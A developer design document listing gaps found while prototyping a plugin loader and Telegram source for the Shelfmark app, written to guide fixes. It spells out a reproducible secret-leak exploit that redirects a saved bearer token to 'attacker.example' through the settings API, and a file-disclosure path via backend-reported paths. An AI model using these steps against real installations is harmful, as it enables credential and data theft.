# External sources: gaps found while building one

This is **demo code for a feature that does not exist upstream**. The loader
([external-sources.md](external-sources.md)), the Telegram source in `plugins/telegram_bridge/`
and the two failure examples in `examples/external-sources/` exist to find out what an external
source needs from the core that the core does not give it. This page lists what was found, most
important first. Nothing here is a promise; it is the to-do list a real loader would have to answer.

## What was built to find them

| | |
|---|---|
| Loader | `EXTERNAL_SOURCES_DIR`: imports every module or package in a folder after the built-in sources |
| Real source | `plugins/telegram_bridge/`: searches Telegram chats and downloads files through a separate HTTP bridge. Tested against a fake bridge (unit tests) and against the bridge's own demo mode in a container (search, download, flood wait, broken download, cancel) |
| `examples/external-sources/crash_on_import.py` | a source that registers itself and then crashes |
| `examples/external-sources/leaky_test_button.py` | the secrets gap below, as a reproducible exploit |

## Blocking for anything beyond an experiment

### 1. A source cannot guard its own secrets

`ACTION_SECRET_DESTINATIONS` (`core/action_secrets.py`) stops a Test action from sending a stored
password to an address the user just edited. It is a static dict in core, and an action that is
not in it is not checked. An external source cannot add itself.

Reproduced with `leaky_test_button.py` (a Test button written the way the built-in ones are,
minus the table entry):

1. save `LEAKY_URL=https://legit.example` and `LEAKY_TOKEN=<secret>`; the settings API never returns
   the token (the field value is empty);
2. call `POST /api/settings/leaky_config/action/test_leaky` with only `{"LEAKY_URL": "https://attacker.example"}`;
3. Shelfmark sends `Authorization: Bearer <secret>` to the attacker's address.

The same request against the built-in slskd tab is refused ("The address changed, so the saved API
Key is not sent there"). Anyone who can call the settings API, which is every visitor when
`AUTH_METHOD=none`, can turn a write-only secret into a readable one. Both behaviours are pinned
in `tests/external_sources/test_examples.py`; the leak test is meant to fail the day core guards
plugins.

Workaround today: a callback with no `current_values` parameter reads only saved settings.
Proper fix: a source declares the secret/address pairing next to its fields, and
`execute_action` enforces it for every tab, built-in or not.

### 2. No stable surface and no version

A plugin imports the same modules the built-in sources do. What the Telegram source actually
needed:

- stable by convention: `shelfmark.release_sources` (`ReleaseSource`, `DownloadHandler`, `Release`,
  `ReleaseProtocol`, column types, `SourceActionButton`, `SourceUnavailableError`, `register_*`),
  `shelfmark.core.settings_registry` (fields, `register_settings`), `shelfmark.core.config.config`,
  `BookMetadata`, `ReleaseSearchPlan`, `DownloadTask`;
- internal but unavoidable: `shelfmark.core.formats.get_supported_formats_for` (the user's format
  filter), `shelfmark.core.logger.setup_logger` (the stdlib logger does not reach Shelfmark's log);
- avoided on purpose: `shelfmark.download.network` / `http` (egress-aware sessions), `staging`,
  `orchestrator`, `user_db`.

Nothing says which of these may change. Needed: one module that re-exports exactly the supported
surface (including the two internals above) with an `API_VERSION`, and a loader that refuses a
plugin needing a newer one.

### 3. Failures inside a plugin are only isolated at import time

The loader rolls back a source that crashes while importing, rejects name collisions, and the
source list survives a source that raises in `is_available()`. A plugin that hangs or loops in
`search()` or `download()` is not contained, and an unexpected exception there is a bare 500 for
that request (the release route catches specific exception types only). Real isolation needs the
source to run out of process.

## Friction found by building the Telegram source

### 4. Handler instances live for one call

`get_handler()` builds a new handler per call, but `post_process_cleanup()` is where a source that
leaves files outside Shelfmark's workspace (the bridge's shared folder) has to purge them, and it
receives only the task. The Telegram handler keeps `task_id -> bridge job` in a module-level
dict. A documented per-task scratch value (for example a `source_state` dict on `DownloadTask`)
would remove that.

### 5. Shared folder and read-only paths

A file returned from outside `TMP_DIR` is copied, never moved, and nothing validates where it
came from. A source whose backend reports a path can be made to hand Shelfmark any file it can
read (`/config/users.db` is a book if the backend says so). The Telegram handler refuses paths
outside a configured folder after resolving symlinks. That check belongs in the core, as a
"allowed roots" a source declares.

### 6. Closed protocol enum, source names in core

`ReleaseProtocol` is a closed enum, so the Telegram source uses `HTTP`. Core special-cases some
sources by name (`auto_download.py` for slskd and audiobookbay, `orchestrator._FILENAME_ID_SOURCES`,
`housekeeping.py`); an external source gets none of that, so its failure and retry behaviour is
whatever the generic path does.

### 7. Proxy and egress

The built-in sources go through `download.network`, which honours the user's proxy, Tor and
DNS settings. A LAN service must not. The plugin uses plain `requests` with `trust_env=False`.
The contract should say which one a plugin is meant to use, and offer both.

### 8. Smaller things

- `is_available()` runs on every listing of the sources, so it must not do network I/O. That is
  true for built-ins but undocumented.
- A settings tab is placed by `order` alone: 41 to 50 lands under "Release Sources".
- There is no list of loaded plugins in the UI or the debug bundle, only the startup log and an
  `external` flag on `GET /api/release-sources`.
- Rollback of a failed plugin also drops anything a core module registered lazily during that
  import (settings registries do not record an owner).
- No hot reload or unload; the image has no pip, so a plugin brings no dependencies.
- Tests of a plugin need registry isolation (`tests/external_sources/conftest.py`); a public test
  helper would help.

## What worked without any change

- The UI: tabs, release columns, the "Search wider" button, the settings page with conditional
  fields and a Test button, the activity queue with progress, flood-wait messages and errors.
- The pipeline: queueing, post-processing, naming and the copy into the books folder.
- Cancel: `cancel_flag` reaches the handler, which cancels the job in the bridge.
